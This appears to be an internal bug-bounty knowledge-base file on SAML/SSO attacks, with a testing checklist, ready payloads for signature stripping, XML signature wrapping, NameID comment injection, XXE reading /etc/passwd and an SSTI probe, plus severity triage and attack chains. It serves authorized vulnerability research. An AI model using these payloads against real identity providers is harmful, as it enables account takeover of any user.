# SAML / SSO Attacks — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model

SAML SSO bugs pay High-Critical because a single forged/altered assertion can grant
account takeover of ANY user, including admins, across every service trusting that IdP.
XML parsers are notoriously inconsistent between the component that verifies the
signature and the component that reads the value a decision gets made on — that gap is
where every attack below lives.

## Testing Checklist

1. Find SAML endpoints: grep recon URLs for `saml|sso|idp|sp|shibboleth`; key paths
   `/saml/acs` (AssertionConsumerService), `/sso/saml`, `/auth/saml/callback`,
   `/Shibboleth.sso`, ADFS endpoints.
2. Capture a valid `SAMLResponse` (POST binding = raw base64; Redirect binding = raw
   DEFLATE, NOT gzip — decode accordingly before editing).
3. Try signature stripping first (cheapest): delete `<ds:Signature>` entirely, edit
   `NameID` to a target identity, re-encode, submit.
4. Try XML Signature Wrapping (XSW1-XSW8): relocate the signed assertion to a secondary
   position, inject a new unsigned/attacker-controlled assertion in the primary position.
5. Try comment injection in `NameID` if your identity is attacker-registerable
   (`admin@company.com<!---->.evil.com`).
6. Try XXE in the assertion body if the XML parser isn't hardened.
7. Check whether `<AudienceRestriction>` is validated — an assertion intended for IdP-A
   accepted by SP-B is a federation-boundary bypass.
8. Check replay: does the SP accept the SAME assertion twice within its validity window
   (no one-time-use / nonce tracking)?

## Technique / Payload Library

**Signature stripping**
```
1. echo "BASE64" | base64 -d | xmllint --format - > saml.xml
2. Delete the entire <Signature> element
3. Change NameID to admin@company.com
4. base64 -w0 saml.xml   # re-encode, URL-encode before sending as the SAMLResponse param
5. Submit — if the server doesn't verify signature PRESENCE, this is admin ATO
```

**XML Signature Wrapping (XSW)** — signature still validates (it covers the ID it was
issued for); the vulnerable app processes the FIRST assertion found in document order,
which you make the attacker-controlled one:
```xml
<saml:Response>
  <saml:Assertion ID="evil"><NameID>admin@company.com</NameID></saml:Assertion>  <!-- processed -->
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- valid, covers ID=legit --></ds:Signature>
  </saml:Assertion>
</saml:Response>
```

**Comment injection in NameID** (CVE-2017-11428 Ruby-SAML/OneLogin, CVE-2016-5697) —
exploits a C14N-vs-text-extraction disagreement about where a comment ends:
```xml
<NameID>admin@company.com<!---->.evil.com</NameID>
<!-- Signed digest covers "admin@company.com.evil.com" (comment stripped before signing).
     App's parser reads only up to the comment: "admin@company.com" — a DIFFERENT
     effective identity than the one that was actually signed. -->
```

**XXE in the assertion**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<saml:Assertion><NameID>&xxe;</NameID></saml:Assertion>
```

**NameID probe values**: `admin@company.com`, `administrator@company.com`,
`support@target.com`, any email from disclosed reports on this program, `${7*7}` (tests
whether NameID gets rendered into a server-side template → SSTI).

**Tools**: SAML Raider (Burp extension, automated XSW), or manual
`base64 -d > saml.xml` → edit → `base64 -w0` → URL-encode → send.

## Severity Triage

| Finding | Severity |
|---|---|
| XSW successful | Critical — ATO any user |
| Signature stripping accepted | Critical — ATO any user |
| Comment injection accepted | High — ATO admin |
| XXE in assertion | High — file read / SSRF |
| NameID manipulation (no sig bypass) | Medium/High, depends what NameID maps to |

## Known False-Positive Patterns

- Modifying only non-security-relevant attributes (display name, locale) without altering
  `NameID`, `AuthnContext`, or role-bearing `AttributeStatement` values crosses no
  authorization boundary — informational, not a vulnerability.
- "SAMLResponse accepted on the wrong endpoint" claims that never actually trigger an
  authentication decision are not findings — confirm the SP issues a real session.
- A signature that DOES validate correctly against the assertion you sent is not a bypass
  — the bug is specifically a disagreement between what was signed and what was trusted.

## Evidence Requirements

- The modified `SAMLResponse` (base64, pre/post edit) and the resulting authenticated
  session as a different/elevated identity than the one the assertion was originally
  issued for.
- Confirmation that the signature check still reports "valid" while identity differs
  (screenshot/log of SP accepting), proving the trust gap rather than a disabled check.

## Related Writeups

- `writeups/processed/authentication-bypass-saml-bug-in-github-worth-15000.md` — SAML bug
  in GitHub, $15,000.
- `writeups/processed/authentication-bypass-slack-saml-authentication-bypass.md` and
  `...slack-saml-authentocation-bypass.md` — two independent Slack SAML auth-bypass
  writeups; worth comparing both for which mechanism (signature vs NameID vs audience)
  each one actually exploited.

## Chains

- **ATO**: XSW + missing `AudienceRestriction` validation = cross-tenant admin ATO via a
  single forged assertion.
- **Auth-bypass**: signature-stripping is the textbook pattern — capture → strip
  `<ds:Signature>` → edit NameID → re-encode → POST `/saml/acs` → if
  `wantAssertionsSigned=false`, admin session issued with zero cryptographic challenge.
- **OAuth**: SAML-fronted OAuth issuers turn an assertion-level bug into token-level ATO —
  XSW altering NameID to admin causes the SP's OAuth token endpoint to issue a bearer token
  carrying admin claims, which then unlocks every downstream OAuth-scoped API.
- **XXE**: the assertion parser is a separate XML-processing surface from the signature
  verifier; test both independently (see `memory/targets/xxe.md`).

## Trending additions -- 2026-11-09 -- web research

**Parser differentials as a named, recurring class (PortSwigger Top 10 2025, #10).** This is the
general case the comment-injection technique above is one instance of: the XML parser used to
VERIFY the signature and the XML parser/library used to EXTRACT the value the app actually trusts
can be two different pieces of code that interpret the same document differently. A 2025-era
ruby-saml bug reportedly reused this exact pattern (parser-A vs parser-B disagreement on the same
assertion) independent of the older CVE-2017-11428 comment-injection gadget — meaning this class
keeps recurring in new libraries, not just the originally-disclosed ones. Test implication: when
XSW and comment-injection both fail, explicitly ask "does this SP use a DIFFERENT XML parser/path
for signature verification than for value extraction?" (check for two different XML libraries in
the stack trace, or a signature-verification step that happens before DOM-walking vs after) rather
than concluding the endpoint is hardened.

## Sources

- `skills2/skills2/hunt-saml/SKILL.md`
- writeups/index.md + writeups/processed/ (authentication-bypass-* entries above)
- Trending section (web, accessed 2026-11-09): [Top 10 web hacking techniques of 2025](https://portswigger.net/research/top-10-web-hacking-techniques-of-2025) — #10 Parser Differentials (ruby-saml case).
